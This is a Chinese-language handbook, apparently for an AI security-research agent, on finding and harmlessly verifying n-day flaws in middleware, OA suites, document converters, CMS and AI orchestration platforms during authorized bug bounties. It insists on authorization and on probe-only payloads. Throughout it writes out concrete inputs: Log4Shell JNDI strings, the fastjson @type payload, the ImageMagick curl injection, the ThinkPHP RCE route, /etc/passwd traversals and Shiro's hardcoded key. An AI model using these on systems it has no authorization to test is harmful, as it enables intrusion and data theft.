> LANSU 参考资料：原技术文档经链接适配。旧工具名、端口、目录、账本命令和永久策略不是当前宿主能力或授权；执行以 research-workflow 和 native-tools.md 为准。不要直接运行旧示例。

# 组件 nday 漏洞测试手册（指纹 → CVE → 无害验证）

组件方向统一由 [component-vulnerability-analysis](../../component-vulnerability-analysis/SKILL.md) 组织实际调用、部署/回补、配置与可达性分析；本篇按已识别组件提供nday资料，不替代功能推理，也不因列入清单就要求投递PoC。无适用CVE时继续调用方与集成边界。

组件及版本指纹是调查**已知洞（nday）**的候选来源，不证明目标保留相应缺陷或必须发送探针。这篇提供指纹来源、按组件的 nday 清单及验证参考，具体研究引到专篇；按已观察业务、源码/构建、部署配置与实际消费者选择能增加证据的假设。缺前置条件保留具体 `pending/blocked` 与恢复条件，不因没有功能参数就跳过静态分析，也不要求扫完组件清单才能交接。

只有功能线索、尚无组件指纹时，先按 [功能与组件推理](feature-component-analysis.md) 从处理语义推断候选，再核真实调用与部署；开源库、插件、传递依赖、fork 和自研替代实现都在范围内。本文提供已知漏洞分支；调用方集成、配置或新根因的分析不以命中本文清单或已有 CVE 为前提。

## 0. 红线（组件 nday 翻车率最高，先看这段）

- 只证**存在**，不落地破坏。反序列化/OGNL/JNDI 只发**探测型** payload（DNSlog 带外 / URLDNS / `{{7*7}}` 回显），**禁发直接 `exec`/spawn 进程的 gadget**——很多反序列化链一发就起进程、甚至打挂 JVM。
- 禁 webshell 落地、禁 `drop`/`truncate`/`delete`、内网横移即停、禁 DoS 型 payload。
- 国产 OA / CMS 的满天飞 POC 大多是 **getshell 版**——**必须改成无害探针（DNSlog/延时/读 `/etc/passwd`）再发**，禁原样跑网上 EXP。
- 与 `rules` 冲突以 rules 为准；报告版式认 `vuln-report-format.md`，本篇不定级。
- **默认口令/弱口令不是默认步骤。** 按 `rules/src-value-hunting.md` §1.0，线上猜测只有当前项目授权及 SRC 规则明确允许该方式，并具备受控测试账号、频率与总量预算、停止条件才安排；规则禁止则不做，已有明确许可可复用。遇限流/锁定或预算到达即停，不换 IP/账号规避。缺条件记 `pending/blocked`，可继续独立的源码、配置与权限研究。
- 清单中的版本、路径、默认值与“无害”说明只提供研究线索，不授权执行。先核当前部署、消费者、完整校验及操作副作用；HTTP 状态变化、页面可达或产品正常能力不等于漏洞，确认身份/受保护能力须有正常或拒绝对照，受控证据足够即止。

## 1. 先拿指纹（组件+版本从哪来）

服务端渲染器的Playwright/Puppeteer依赖或浏览器指纹，转 [server-browser-security](../../server-browser-security/SKILL.md) 核实际内核、二进制构建、平台/补丁、池与控制面隔离。已有实际构建和公告清单时使用其离线证据关联；自动化库版本不是浏览器漏洞适用证明，WebKit/JSC不套V8公告，不因版本旧就直接投递公开PoC。

- **响应头**：`Server` / `X-Powered-By` / `X-Jenkins`(带版本号，直接比对) / `X-Jenkins-Session` / `X-Application-Context`(Spring Boot)。
- **特征路径**（一访问就露）：`/console`(WebLogic) `/manager/html`(Tomcat) `/actuator` `/druid` `/nacos` `/nexus` `/service/rest`(Nexus) `/jenkins`+`/script` `/jmx-console`(JBoss) `/_ignition`(Laravel) `/swagger-ui.html`。
- **Set-Cookie 特征**：`rememberMe=deleteMe`(Shiro) `JSESSIONID`(Java) `CASTGC`(CAS)。
- **版本号**：`/META-INF/MANIFEST.MF`、`readme.txt`、`package.json`、JS/CSS 注释、favicon.ico hash(`shodan http.favicon.hash=` / EHole 指纹库)。
- 指纹命中后记录来源与版本置信度，比对 nday 影响范围、配置和实际消费者；只有具体假设与授权条件支持时才选择验证探针，指纹本身不证明漏洞适用。

## 2. 组件 nday 清单（按类；落地引专篇）

> **开源系统（源码全公开）走独立篇**：若依 RuoYi / JeecgBoot / xxl-job 等 → `opensource-framework-nday-test.md`（白盒 `checkout tag` 定位固定路由 / 默认口令 / `${}` mapper，与本篇商业组件·中间件的二进制黑盒打法不同）。本篇只收商业组件与中间件。

### 2.1 Java 中间件 / 框架

**WebLogic**（`/console`、`:7001`）
- 未授权 CVE-2020-14882/14883：`/console/css/%252e%252e%252fconsole.portal` 未授权进控制台。**无害验证**：只打 14882 看能否未授权拿到 `console.portal`(200管理页仅作可达观察；核受保护数据/动作及鉴权链)，别急着接 14883 命令段。
- T3/IIOP 反序列化：CVE-2015-4852 / 2017-3248 / 2018-2628 / 2018-3191 / 2019-2725(wls-wsat) / 2020-2551(IIOP) / 2023-21839。**无害只判 T3 是否开**（`nc host 7001` 发 `t3 12.2.1\n` 看回 `HELO`），落地 → `deserialization-test.md`。

**fastjson / jackson autoType**（JSON 接口，报错带 `com.alibaba.fastjson`）
- 版本雷区：≤1.2.24(默认开 autoType) / 历史≤1.2.47缓存绕过案例（是否成立另核类型白名单、配置、依赖/类路径及部署） / ≤1.2.68(`expectClass` 绕过)。
- **无害验证（关键，别直接打 JdbcRowSetImpl/TemplatesImpl 落地）**：发 `{"@type":"java.net.Inet4Address","val":"{dnslog}"}` 或 `java.net.URL` → DNSlog 命中先记录唯一解析行为；结合实际类型解析/消费者与正常/拒绝对照判断 autoType，不由外联直接确认漏洞/RCE。**保留该层证据后停**，JNDI 落地链 → `jndi-injection-test.md`。
- jackson：CVE-2017-7525 / 2019-12384(`enableDefaultTyping`+h2/logback gadget)，同样 DNSlog 探测。

**Spring**
- Spring4Shell CVE-2022-22965(`class.module.classLoader.*` 改 Tomcat 日志写 JSP)：该绑定会改变 Tomcat AccessLogValve 日志格式，属于配置写操作；500/行为差不证明漏洞。优先在自有隔离构建确认路径；线上仅在受控实例、已知原值与可验证恢复条件下按配置修改处理，保存原值、终态和恢复证据。没有恢复条件不发送此参数，保留静态/环境证据。
- Spring Cloud Gateway CVE-2022-22947 / Spring Cloud Function CVE-2022-22963(`spring.cloud.function.routing-expression` 头 SpEL)：走 `el-injection-test.md`。
- Actuator 暴露：见 §2.3。

**Tomcat**
- CVE-2017-12615(PUT 写 JSP，`readonly=false`)：无害 PUT 一个纯文本 `.txt`(`PUT /x.txt`)看 201/回读，**不传 JSP**。
- CVE-2020-1938 Ghostcat(AJP `:8009` 文件读/包含)：只读 `WEB-INF/web.xml`，不包含上传文件。
- manager 默认配置线索（`/manager/html`，上游示例 `tomcat/tomcat`）：不因发现入口就尝试口令，线上猜测先满足 §0 门槛。401→200 仅是响应变化；结合可核的受控账号身份、受保护管理能力与正常/拒绝对照判断认证结果，不部署 war；缺条件保留 `pending/blocked`。

**JBoss/WildFly**：`/jmx-console` `/web-console` `/invoker/JMXInvokerServlet`；CVE-2017-12149(HttpInvoker 反序列化 → `deserialization-test.md`)；只验证 console 可未授权访问。

**Struts2**：S2-045/046/048/057/016/032 OGNL → `el-injection-test.md`（无害 `${233*233}` 回显 / DNSlog）。

**Shiro**：`rememberMe` 反序列化（硬编码 key `kPH+bIxk5D2deZiIxcaaaA==` 等）→ `deserialization-test.md`；指纹 `Set-Cookie: rememberMe=deleteMe`。

**Log4Shell** CVE-2021-44228：`${jndi:ldap://{dnslog}/x}` 塞 UA/各输入点，DNSlog 探测 → `jndi-injection-test.md`。

### 2.2 制品库 / 注册中心 / 配置中心（未授权 + nday 双打）

- **Nexus**（`/service/rest`、`Server: Nexus`）：CVE-2019-7238(未授权 EL RCE) / CVE-2020-10199/10204(认证后 EL)；无害发 `${233*233}` 看回显 `54289`。
- **Nacos**（`/nacos`）：CVE-2021-29441(`User-Agent: Nacos-Server` 绕 auth)→ 只读 `/nacos/v1/auth/users?pageNo=1&pageSize=9` 看能否未授权列用户，**不加管理员账号**；`nacos/nacos` 仅作上游默认配置线索，线上猜测须满足 §0 门槛。
- **Apollo/Eureka/Zookeeper/etcd/Consul**：未授权配置读(`/eureka/apps`、`:2181`、`:2379`、`/v1/kv/?recurse`)常含 DB 密码/密钥/token → 读到即证信息泄露(`info-leak-test.md`)；Consul 服务注册 RCE → `ssrf-test.md` 内网投递。
- **Harbor**：CVE-2019-16097(`/api/users` 未授权注册管理员)→ 注册接口可达仅为候选；未创建/核实际权限不称管理员注册已确认，受控隔离样本可验证状态，线上缺恢复条件保留静态证据。
- **Druid 监控**（阿里连接池，`/druid/index.html`）：未授权 → session 明文/SQL 监控/URI 枚举，信息泄露为主、配 session 可越权；查询实际非公开监控内容与身份权限对照；200页面本身只证明可达。

### 2.3 监控 / 管理面板 / DB 管理

- **Spring Boot Actuator**：`/actuator/env`(捞环境变量密钥/DB 密码)、`/actuator/heapdump`(**下载堆内存 → 离线 `strings`/工具捞明文口令/token/session，读即证不改服务端**)、`/actuator/jolokia`(→ `reloadByURL` logback JNDI RCE → `jndi-injection-test.md`)、`/actuator/gateway`。
- **H2 Console**（`/h2-console`）：JDBC `CREATE ALIAS ... AS` RCE → `jndi-injection-test.md`。
- **phpMyAdmin**：弱口令候选须先满足 §0 在线猜测门槛；已有合法身份时再按实际权限、消费者与具体假设调查数据库能力（参考 `injection-test.md` §数据库落地，仍禁止写 shell）。另有 CVE-2018-12613(`?target=` LFI→RCE)，是否适用按版本/部署与校验证据判断。
- **Grafana**：CVE-2021-43798(`/public/plugins/{plugin}/../../../../etc/passwd` 任意文件读)——无害读 `passwd`/`grafana.db` 捞密钥。
- **Kibana**：CVE-2019-7609(Timelion 原型链 RCE)→ 原理 `prototype-pollution-test.md`。
- **Jenkins**：`/script`(Groovy 控制台；核实际提交、执行权限和执行结果，页面可达不等于 RCE)、CVE-2018-1000861(未授权 Groovy 元编程)、CVE-2019-1003000(沙箱绕过)、CVE-2024-23897(CLI 任意文件读 `java -jar jenkins-cli.jar -s URL @/etc/passwd` 无害读)；`X-Jenkins:` 头带版本直接比对。
- **GitLab**：CVE-2021-22205(未授权 ExifTool RCE，畸形图片)——无害发 DNSlog 型；CVE-2023-2825(路径穿越任意读)。

### 2.4 国产 OA / 应用（打点重灾区，POC 满天飞 → 必须改无害）

- **泛微 e-cology/e-office**（`/weaver/`）：前台 SQL、BeanShell RCE、`officeserver.php` 上传、`/api/...` 未授权 → 只跑 SQL 延时/文件读，不上传 shell。
- **用友 NC/U8/GRP**（`/nc/`）：`NCFindWeb` 文件读、`BshServlet` BeanShell RCE、CVE-2023 反序列化 → BshServlet 无害发 `bsh.script=print("test")` 看回显。
- **通达 OA**（`/ispirit/`）：任意上传+文件包含 getshell、未授权 API → 只验证上传点回显路径、不含 shell。
- **致远 A8**：`htmlofficeservlet` 写 shell、`ajax.do` 反序列化、未授权 → 无害只验证接口可达。
- **金蝶 / 蓝凌 / 帆软 / 万户 / 亿赛通 / 深信服**：帆软 `ReportServer` 反序列化+文件读(`/webroot/decision`)、蓝凌前台 SSRF+RCE、亿赛通电子文档 RCE …… 指纹命中后先核相关公告/源码与当前部署、版本、配置和消费者，再选择有依据且符合 §0 条件的验证。
- 国产 OA nday 应按官方公告、修复与根因材料核适用前提；公开 POC 只作研究材料，改成“无害”形式也不自动满足授权或部署条件。证据不足保留具体未知，禁原样跑 getshell 版 EXP。

### 2.5 图形 / 文档处理（配合上传口、转换口、导出口）

- **ImageMagick**：ImageTragick CVE-2016-3714(`.mvg`/`.svg` delegate 命令注入，`fill 'url(https://x"|curl {dnslog})'`)——无害用 DNSlog；CVE-2022-44268(PNG 读任意文件)。
- **Ghostscript**：CVE-2018-16509 / 2019-6116 / 2023-36664(`-dSAFER` 绕过 RCE)，上传 PDF/EPS 触发。
- **FFmpeg**：`.m3u8`/`.avi` 内嵌 `concat:`/`file:` → SSRF+本地文件读 → `ssrf-test.md` / `path-traversal-lfi-test.md`。
- **LibreOffice / soffice**（`.docx`/`.odt`/`.xlsx`→PDF 转换/预览）：`.fodt`/`.odt` 内嵌 Basic 宏 + `document-event` 自动执行、历史转换 RCE——无害只弹计算/带外的宏，不落 shell。
- **Pandoc**（Markdown/HTML→PDF）：CVE-2023-35936（`<iframe>`/`![](../../../../native-tools.md)` 经 `--pdf-engine` 读本地文件）、`raw` HTML/tex 透传——无害只读一行 `/etc/passwd`。
- **ExifTool**（上传后提取元数据/EXIF）：CVE-2021-22204（恶意 `.djvu`/`.jpg` 元数据命令注入，即 GitLab 那条）——无害 DNSlog。
- **XSLT/XML 处理器** → `xslt-injection-test.md` / `xxe-test.md`。
- 触发口：任何「上传图片/视频 → 服务端转码/缩略图/加水印/转 PDF」→ 见 `剧本/上传口`。

### 2.6 CMS / Web 框架

- **ThinkPHP**：CVE-2018-20062(`?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=...`)多版本 RCE——无害 `vars[1][]` 换 `phpinfo`/回显字符，不写文件。
- **Laravel**：`/.env` 泄露 + Debug CVE-2021-3129(Ignition `/_ignition/execute-solution` RCE)。
- **Drupal**：Drupalgeddon2 CVE-2018-7600 / Drupalgeddon3。
- **Solr**：Velocity RCE CVE-2019-17558(`params.resource.loader.enabled` VelocityResponseWriter)——无害 `#set($x=233*233)$x` 回显。
- **Apache OFBiz**：CVE-2023-49070 / 2023-51467(XML-RPC 反序列化 → `deserialization-test.md`)。
- **ElasticSearch**：CVE-2015-1427(Groovy 沙箱绕过) / 2014-3120(MVEL) / 未授权 `:9200` 直接读数据——无害用返回计算表达式验证，不 `exec`。
- **WordPress**：插件 nday 为主（`/wp-content/plugins/{名}/readme.txt` 拿版本）→ 比对插件 CVE。

### 2.7 工作流 / 调度 / 规则引擎 / 低代码 / AI 编排平台（设计内就有脚本位）

**共性**：脚本/表达式/任务是产品正常能力。按 source→输入控制→校验→配置存储→worker/引擎消费→执行身份→实际效果追链；匿名可读配置、UI 可达、创建 accepted 或算术求值分别记观察。未授权调用受保护执行器、受限表达式逃出预期沙箱等才是待证边界；RCE 需能归因到具体执行 sink、当前可控输入与未经授权的代码/命令效果。worker 拒绝、仅预览/存储或正常授权脚本不得升级 RCE。

- **工作流 / BPMN**：Activiti / Flowable / Camunda——流程定义里 `scriptTask`（Groovy/JS/Python）、`${}` JUEL、`camunda:expression`；部署流程或调 REST（`/engine-rest/`）建实例即触发。
- **自动化 / 低代码**：n8n（`Function`/`Code` 节点跑 JS，vm2 沙箱逃逸历史 CVE）、Node-RED（`function` 节点、`/flows` 未授权导流）。
- **ETL / 数据集成**：Kettle / Pentaho PDI（`Modified Java Script Value`、`User Defined Java Class` 步骤）；Pentaho BA Server CVE-2022-43769（Spring `getBundle` SSTI）+ CVE-2022-43939（鉴权绕过）。数据源口另见 `injection-test.md`「JDBC URL 攻击」。
- **任务调度**：Apache Airflow（DAG 即 Python 代码；CVE-2020-11978 / 2022-40127 example dag 命令注入、`/api` 未授权）、DolphinScheduler 海豚调度（`shell`/`python` 任务节点；CVE-2023-49109 switch 未授权、JNDI）、Apache NiFi（`ExecuteScript`/`ExecuteProcess` processor）、PowerJob（在线 `Groovy` 处理器，CVE-2023-29923 未授权）。XXL-JOB 见 `opensource-framework-nday-test.md` §5。
- **AI / LLM 编排平台**（AI 智能客服 / 知识库 / Agent 后台的底座，RCE 高发且多为**未授权直达**）：
  - **Langflow**：CVE-2024-7297 / CVE-2025-3248——`/api/v1/validate/code` **未授权** `exec` 任意 Python（2025 被大规模利用）；无害只跑 `233*233` / DNSlog 的代码。
  - **Flowise**：`/api/v1/` 多路由鉴权缺失（CVE-2024-31621）+ 自定义 `Function`/`Tool` 节点跑 JS。
  - **Dify**：工作流 `code` 节点（Python/JS 沙箱，历史逃逸）、`/console/api` 面、SSRF。
  - **LangChain**：`PALChain`/`LLMMathChain` 走 `eval`（CVE-2023-29374 / experimental CVE-2023-36258）、`load_chain` 远程加载。
  - **Ollama**：CVE-2024-37032（Probllama 路径穿越写文件 → RCE）、`/api/pull` SSRF。
  - **Gradio**：CVE-2023-51449（`/file=` 任意文件读）、SSRF；ComfyUI 自定义节点供应链。
  - 分流：对话口让模型调工具跑命令 → `agent-tool-exec-test.md`；prompt 模板 SSTI（Jinja2）→ `injection-test.md` §SSTI；AI 工程组件、请求和数据权限分流 → `llm-security-test.md`；纯聊天越狱不作为 SRC 开场。

落地：脚本 / 表达式引 `injection-test.md`（eval·SSTI），反序列化引 `deserialization-test.md`，JNDI 引 `jndi-injection-test.md`。**禁**在业务站真 exec 落 shell。

## 3. 无害验证方法学（组件 nday 专属）

1. **版本比对法**：版本/指纹用于候选路由；核部署构建、配置和前置条件，不能只凭版本认漏洞。静态根因与线上等价性分别写证据。
2. **未授权访问法**：区分 200 登录壳、业务拒绝、公开共享、只读配置与受保护动作；有权限基线、实际敏感结果及正常/拒绝对照才确认相应未授权能力。
3. **带外回显法（DNSlog）**：反序列化/JNDI/fastjson/ImageMagick/Log4j——唯一探针与正常/拒绝对照关联实际请求者、消费路径和时间窗口；DNS 命中只证明该解析/外联行为，不能单独证明反序列化或命令执行。确认当前边界证据后停在该层，不自动升级后果。带外域**优先用该企业 SRC 公告/规则里指定的官方 dnslog/oast 验证地址**（证据落官方后台可核实、最硬；同 `ssrf-test.md` 验证顺序），公告没给才用自己的 DNSLog 兜底。
4. **表达式回显法**：EL/OGNL/SpEL/SSTI/Velocity 发 `233*233` 观察特定算术是否被服务端求值；先排除字符串回显、客户端计算和正常受限表达式。它不单独证明任意代码/命令执行或沙箱逃逸。
5. **无害读法**：任意文件读只读 `/etc/passwd`/版本文件；heapdump 下载后离线捞——**读即证，绝不写**。
6. **延时法**：用配对正常/延时/否定变体与独立消费证据排除网络、限流和类型校验；慢响应仅作线索。

**禁**：webshell 落地、`drop`/`truncate`/`delete`、内网横移、直接 spawn 进程的反序列化 EXP、DoS 型 payload、原样跑网上 getshell EXP。

## 4. 落地引哪篇（本篇只到「证明存在」，落地进专篇）

| 组件洞类型 | 落地专篇 |
|---|---|
| 反序列化（WebLogic T3 / Shiro / JBoss / fastjson 落地 / OFBiz） | `deserialization-test.md` |
| JNDI / Log4Shell / H2 CREATE ALIAS / jolokia | `jndi-injection-test.md` |
| EL / OGNL / SpEL / Struts2 / Confluence / Nexus EL | `el-injection-test.md` |
| SSTI / Velocity / FreeMarker | `injection-test.md` §SSTI |
| SQL→数据库外部执行能力（文件/扩展/PROGRAM 等） | [数据库注入到执行边界](injection-test.md)：版本/权限/消费者分别核；不默认写 shell 或启用配置 |
| 上传 getshell / 图形组件转码 | `file-upload-test.md` + `剧本/上传口` |
| 内网组件投递（Fastcgi / Docker / K8s / Consul） | `ssrf-test.md` §内网服务投递 |
| 容器 / K8s 暴露面 | `k8s-container-escape-test.md` |
| 任意文件读 | `path-traversal-lfi-test.md` |
| 工作流/调度/AI 编排平台脚本位（表达式·脚本节点·未授权 exec） | `injection-test.md`（eval·SSTI）/ `agent-tool-exec-test.md` |
| 上传即被转换器处理（ImageMagick/FFmpeg/LibreOffice/Pandoc/exiftool 转码触发） | `file-upload-test.md`「上传即被解析 / 转换 / 转码触发 RCE」 |

## 5. 领这篇的功能点口

`剧本/组件暴露口`（K8s/制品库/注册中心/中间件/Swagger-actuator/监控面板）；转码类见 `剧本/上传口`；表达式类见 `剧本/模板表达式口`；工作流/调度/AI 编排平台脚本位见本篇 §2.7。指纹可触发本篇的适用性调查；实际验证按部署、消费者与具体假设选择，缺前提保留 `pending/blocked`，不要求整条链或全部类型都发请求。

Spring日志副作用依据：[Tomcat Access Log Valve](https://tomcat.apache.org/tomcat-9.0-doc/config/valve.html#Access_Log_Valve)。
